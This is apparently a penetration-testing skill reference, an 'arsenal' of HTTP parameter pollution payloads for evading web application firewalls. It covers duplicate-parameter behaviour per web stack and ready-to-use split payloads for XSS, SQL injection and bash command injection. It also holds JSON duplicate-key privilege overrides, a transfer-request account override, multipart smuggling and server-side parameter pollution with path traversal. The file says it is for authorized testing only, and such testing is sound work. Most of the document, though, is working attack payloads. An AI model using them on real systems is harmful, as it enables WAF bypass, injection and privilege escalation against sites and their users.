# HPP / Parameter-Pollution Arsenal — `godmode-parameter-pollution`

Exhaustive per-stack pollution payloads and split-injection catalogue. **Authorized testing only** — deliver a benign marker, not a destructive action. `SKILL.md` carries the curated subset.

---

## 1. Duplicate-parameter resolution (verify empirically, then pick the technique)

| Stack / parser | `?p=a&p=b` → | Sees both via | Pollution technique |
|---|---|---|---|
| ASP.NET / IIS `HttpUtility.ParseQueryString` | `a,b` (comma-join) | — | **payload splitting** |
| PHP / Apache | `b` (last) | — | WAF-vs-app last-wins mismatch |
| JSP / Tomcat, Spring `getParameter()` | `a` (first) | `getParameterValues()` | first-wins mismatch |
| Python Flask `request.args.get` | `a` (first) | `getlist()` | first-wins mismatch |
| Python Django `GET[...]` | `b` (last) | `getlist()` | last-wins mismatch |
| Node Express (`qs`) | `['a','b']` (array) | — | array/type confusion |
| Go `net/http` `r.FormValue` | `a` (first) | `r.Form[...]` | first-wins mismatch |
| Ruby Rails / Rack | `b` (last) | — | `;` cloaking, `p[]` array |
| Perl CGI / Apache, mod_perl (libapreq2) | `a` (first, per Carettoni/Di Paola 2009) | `param()` in list context | first-wins mismatch |
| Python / Zope | `['a','b']` (list, 2009 table) | — | type confusion |

## 2. ASP.NET comma-join split (Ethiack, 2025-08-04)

```text
# HttpUtility.ParseQueryString joins dupes with commas; JS treats commas as expression separators.
# Each fragment alone looks benign; ASP.NET rebuilds the signature the WAF never saw whole.
?q=1'&q=alert(document.domain)&q='2            -> reflected JS string: 1',alert(document.domain),'2
?q=<svg x='&q='onload=alert(1)>                 -> <svg x=','onload=alert(1)>  (comma inside the quoted value)
?name=<img src=x&name=%20onerror=alert(1)>      -> <img src=x, onerror=alert(1)>  (space starts a new attribute)
# Ethiack's measured payloads: q=';alert(1),' passed 17.6% of 17 WAF configs;
# q=1'%0aasd=window&q=def="al"+"ert"&q=asd[def](1)+' passed 70.6%.
```

Only where duplicates become `a,b` (ASP.NET, classic ASP, Node sinks that stringify `req.query` arrays) **and** the sink reassembles into one executable value. Inert where the sink keeps an array.

## 3. JSON pollution

```json
// duplicate keys (WAF and app may select different ones: first vs last)
{"role":"user","role":"admin"}
{"amount":1,"amount":1000000}
{"isAdmin":false,"isAdmin":true}

// scalar -> array/type confusion (app expects scalar, sees array)
{"username":"admin","username":["admin","x"]}
{"filter":"active"}            // baseline
{"filter":["active","' OR 1=1-- -"]}
{"id":"1"}  vs  {"id":{"$ne":null}}     // also NoSQL operator injection (godmode-sqli)

// nested-structure / whitespace tricks to confuse the WAF's JSON model (WAFFLED)
{"a":   "clean"  ,"a":"<payload>"}
{"a":"clean"} {"a":"<payload>"}          // two objects separated by a space: Go json.Decoder reads the first and accepts trailing data; Python json.loads rejects
```

## 4. Query-vs-body and location override

```http
POST /transfer?account=victim HTTP/1.1
Content-Type: application/x-www-form-urlencoded

account=attacker&amount=1
```

```text
# Variants to test precedence:
same name in URL + form body          same name in body + JSON (mixed content-type)
same name in cookie + query           same name in header + body
# The app may trust one location while the WAF inspects the other.
```

## 5. Multipart smuggling (WAFFLED, 2025)

```http
POST /api HTTP/1.1
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="p"

clean
--X
Content-Disposition: form-data; name="p"

<payload>
--X--
```

```text
# Boundary/parsing edge cases that make the WAF skip the real part:
- duplicate "name" in Content-Disposition
- boundary with trailing spaces / odd casing of "Content-Disposition"
- nested boundary or charset= tricks in the part header
- LF-only vs CRLF line endings between the WAF's and app's multipart parsers
```

## 6. Parameter cloaking (per stack)

```text
Rails/Rack ';' delimiter:   /path?utm=1;malicious=payload
Encoded '&':                /path?a=1%26malicious=payload
Array notation:             /path?p[]=admin&p[]=user         (Rails/PHP build an array)
Semicolon in PHP (legacy):  /path?a=1;b=2
Extra leading '&':          /path?&malicious=payload
```

Pairs with `godmode-web-cache-poisoning` (slip an unkeyed param into a cached response).

## 7. Split other injections across duplicates (ASP.NET comma-join)

Each line shows the fragments and the exact string the comma-join produces. The comma has to land somewhere the
target grammar ignores or accepts: inside a comment, inside a quoted value, as an SQL list separator, as a JS
comma operator, or inside bash brace expansion.

```text
# SQLi, commas become column separators (MSSQL behind ASP.NET; the Carettoni/Di Paola 2009 example shape):
?id=1 UNION SELECT 1&id=2&id=name FROM sys.tables--     -> 1 UNION SELECT 1,2,name FROM sys.tables--
# SQLi, commas swallowed by comments so every keyword sits in its own parameter:
?id=1/*&id=*/UNION/*&id=*/SELECT/*&id=*/@@version--     -> 1/*,*/UNION/*,*/SELECT/*,*/@@version--
# XSS in a JS string context (Ethiack-style):
?q=1'&q=alert(document.domain)&q='2                     -> 1',alert(document.domain),'2
# XSS in HTML, commas inside a quoted attribute value:
?q=<svg x='&q='onload=alert(document.domain)>            -> <svg x=','onload=alert(document.domain)>
# XSS in HTML, comma ends an unquoted value and a space starts the next attribute:
?name=<img src=x&name=%20onerror=alert(document.domain)> -> <img src=x, onerror=alert(document.domain)>
# XSS, commas inside JS comments:
?x=<script>/*&x=*/alert(document.domain)/*&x=*/</script> -> <script>/*,*/alert(document.domain)/*,*/</script>
# Command injection where the sink runs bash (brace expansion turns the comma into a space):
?cmd={cat&cmd=/etc/hostname}                            -> {cat,/etc/hostname}   (bash only; inert in sh/dash)
```

Invalid shapes to avoid: `<svg,onload=...>` (the comma becomes part of the tag name), `<img src=x,onerror=...>`
(the comma stays inside the unquoted `src` value), `1,UNION,SELECT,...` (not valid SQL).
Confirm the sink reassembles the fragments into one parsable value, otherwise splitting is inert.

## 7b. Server-side parameter pollution (PortSwigger Academy SSPP)

```text
name=peter%23foo                 # truncate server-appended params
name=peter%26foo=xyz             # inject unknown param (no change = injected, ignored)
name=peter%26email=foo           # inject a real internal param
name=peter%26name=administrator  # override; read which copy the internal stack keeps
name=peter%2f..%2fadmin          # REST path traversal in the internal URL
name=peter","access_level":"administrator            # string -> internal JSON
{"name":"peter\",\"access_level\":\"administrator"}  # JSON value -> internal JSON
```

## 7c. JSON interoperability set (Bishop Fox; Trail of Bits 2025-06-17)

```json
{"id":1,"qty":-1,"qty":1}
{"role":"user","ROLE":"admin"}
{"test":1,"test\ud800":2}
{"test":1,"extra":"a"/*,"test":2*/}
{"test":1.0e4096}
{"-":true}
```
Go `encoding/json`: last duplicate wins, keys match case-insensitively, `json:"-,"` binds the key literally named `-`.

## 8. Auth/logic override targets

```text
role, isAdmin, is_admin, admin, account, user_id, uid, amount, price, qty, quantity,
redirect, next, returnTo, callback, state, step, status, verified, 2fa, otp_verified
# Pollute these to override a value the app trusts from one location while the WAF inspects another.
```

## 9. Safe-PoC markers

```text
XSS via split:   alert(document.domain)         (not a credential stealer)
SQLi via split:  version() / @@version          (read-only)
logic override:  show the privileged value returned when you cloak role/account
# Capture: clean payload BLOCKED by WAF vs polluted payload SUCCEEDS — that contrast is the finding.
```
